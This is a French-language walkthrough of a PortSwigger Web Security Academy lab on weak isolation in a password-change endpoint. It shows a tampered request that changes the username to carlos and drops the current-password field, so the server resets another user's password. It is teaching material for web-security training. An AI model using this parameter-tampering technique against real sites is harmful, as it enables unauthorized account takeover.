---
icon: lightbulb
---

# Isolement faible sur un endpoint à double usage

### Weak isolation on dual-use endpoint

{% embed url="https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-weak-isolation-on-dual-use-endpoint" %}

**Description du laboratoire**

Ce laboratoire repose sur une hypothèse erronée concernant le niveau de privilèges de l’utilisateur, basée uniquement sur les paramètres envoyés par le client.\
En exploitant une faille logique dans la fonctionnalité de gestion des comptes, il est possible de prendre le contrôle de comptes arbitraires, y compris le compte administrateur.

**Objectif :**\
Accéder au compte administrateur et supprimer l’utilisateur **carlos**.

**Identifiants fournis :**

* Utilisateur : `wiener`
* Mot de passe : `peter`

<figure><img src="../../.gitbook/assets/{E26372DD-5036-4018-B508-159C238169A4}.png" alt=""><figcaption></figcaption></figure>

**Observation du mécanisme de changement de mot de passe**

Une fois connecté avec le compte `wiener`, une fonctionnalité permet de modifier le mot de passe.\
La requête envoyée au serveur est la suivante :

```bash
csrf=3wgY9AYHzbOWg73KitML2AQkY0fef2kK
&username=wiener
&current-password=peter
&new-password-1=jordan
&new-password-2=jordan
```

Le serveur se base sur le paramètre `username` fourni par le client pour déterminer le compte à modifier.

<figure><img src="../../.gitbook/assets/{0FB80FBF-2698-440E-A47F-98F3CF059ACE}.png" alt=""><figcaption></figcaption></figure>

**Exploitation de la faille logique**

En modifiant la requête, il est possible de cibler un autre utilisateur.

<figure><img src="../../.gitbook/assets/{08AB3451-19B9-46E0-A53C-968957C2C9D4}.png" alt=""><figcaption></figcaption></figure>

De plus, le paramètre `current-password` n’est pas correctement vérifié.

Requête modifiée pour l’utilisateur **carlos** :

{% code overflow="wrap" %}
```bash
csrf=3wgY9AYHzbOWg73KitML2AQkY0fef2kK
&username=carlos
&new-password-1=jordan
&new-password-2=jordan
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{4E75EAA8-6213-4018-A8B0-ECCB0BBA45BA}.png" alt=""><figcaption></figcaption></figure>

Le serveur accepte la requête et modifie le mot de passe du compte **carlos**, sans exiger l’ancien mot de passe.
